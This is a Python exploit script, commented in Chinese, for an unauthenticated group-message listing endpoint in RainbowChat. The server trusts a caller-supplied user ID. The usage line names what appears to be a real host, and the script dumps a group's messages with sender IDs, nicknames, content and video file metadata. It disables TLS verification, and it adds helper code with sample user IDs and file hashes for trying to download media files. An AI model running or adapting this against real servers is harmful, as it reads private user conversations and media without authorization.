#!/usr/bin/env python3
# RainbowChat /rainbowchat-pro/rest_post  processorId=1008 jobDispatchId=26 actionId=8
# 群消息（含媒体）列表 —— 零鉴权。luid 由请求体自报，服务端不校验调用者身份。
# 用法: python3 rainbowchat_group_media_unauth.py https://chat.dxpayapp.com 0000000452 406882
import json, sys, requests

BASE = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'https://<TARGET>'
GID  = sys.argv[2] if len(sys.argv) > 2 else '0000000452'
LUID = sys.argv[3] if len(sys.argv) > 3 else '406882'

URL = BASE + '/rainbowchat-pro/rest_post'

inner = {
    "gid": GID,                 # 群号，10 位数字串，前导 0 必须保留
    "luid": LUID,               # 调用者身份：明文自报，可任意填写
    "orderby": "1",             # 1 = 时间倒序
    "rowcount": "50",
    "starttimestamp": "",
    "includestarttimestamp": "false",
    "endtimestamp": "",
    "endfingerprint": "",
    "includeendtimestamp": "false",
    "msgtypes": "1,2,5,6",       # 1=图片 6=短视频；留空或不传=全部
}
body = {
    "processorId": 1008,
    "jobDispatchId": 26,
    "actionId": 8,
    "newData": json.dumps(inner, ensure_ascii=False),   # 注意：newData 是「JSON 字符串」
    "oldData": "",
}

# 本机挂了 HTTP 代理时必须 bypass，否则拿到代理页/空包 -> 假阴性
s = requests.Session()
s.trust_env = False
s.proxies = {"http": None, "https": None}

r = s.post(URL, data=json.dumps(body, ensure_ascii=False),
           headers={"Content-Type": "application/json"}, timeout=90, verify=False)
print('HTTP', r.status_code, r.headers.get('content-type'), len(r.content))
resp = r.json()
# 注意：成功时 code 也可能是 -1，判据只看 success / returnValue
if not resp.get('success'):
    print('not vulnerable / failed:', resp); sys.exit(1)

rows = json.loads(resp['returnValue']) if isinstance(resp['returnValue'], str) else resp['returnValue']
print('rows =', len(rows))

# 列位（0-based，实测 16 列）
# 0=发送者uid 1=gid 2=chatType(2=群) 3=msgtype 4=内容 5=毫秒时间戳
# 6/7=消息uuid 12="0" 14="0" 15=发送者昵称
for row in rows:
    uid, _, chat_type, msgtype, content, ts, uu1, uu2 = row[0], row[1], row[2], row[3], row[4], row[5], row[6], row[7]
    nick = row[15] if len(row) > 15 else ''
    if msgtype == '6':
        try:
            meta = json.loads(content)
        except Exception:
            meta = {'raw': content}
        print(f'[VID] uid={uid} ts={ts} nick={nick} '
              f"file={meta.get('fileName')} md5={meta.get('fileMd5')} len={meta.get('fileLength')}")
    else:
        print(f'[MSG{msgtype}] uid={uid} ts={ts} nick={nick} content={content}')

# ---- 媒体字节下载面（本目标实测不通，保留作边界判定） -------------------
# BigFileDownloader: GET /rainbowchat-pro/BigFileDownloader?user_uid=<uid>&file_name=<fileName>&file_md5=<md5>&skip_length=0
#   -> 500, 文本回显 "要下载的文件 /data/chatx/file/normal/<md5> 不存在于服务端磁盘上"
# BinaryDownloader:  GET /rainbowchat-pro/BinaryDownloader?user_uid=<uid>&file_name=<fn>&file_md5=<md5>&skip_length=0
#   -> 200, content-length: 0（空体）
def try_download(uid, file_name, file_md5, kind='BigFileDownloader'):
    u = (f'{BASE}/rainbowchat-pro/{kind}?user_uid={uid}'
         f'&file_name={file_name}&file_md5={file_md5}&skip_length=0')
    rr = s.get(u, timeout=90, verify=False)
    print(kind, rr.status_code, len(rr.content), rr.text[:200] if rr.content else '<empty>')

# 示例（取消注释使用）：
# try_download('400257', '10000_8fb9c56c35d426a40856d608785508f0.mp4', '8fb9c56c35d426a40856d608785508f0', 'BigFileDownloader')
# try_download('406948', 'c051b48e0a43aed364a86411d7881bfb.jpg', 'c051b48e0a43aed364a86411d7881bfb', 'BinaryDownloader')
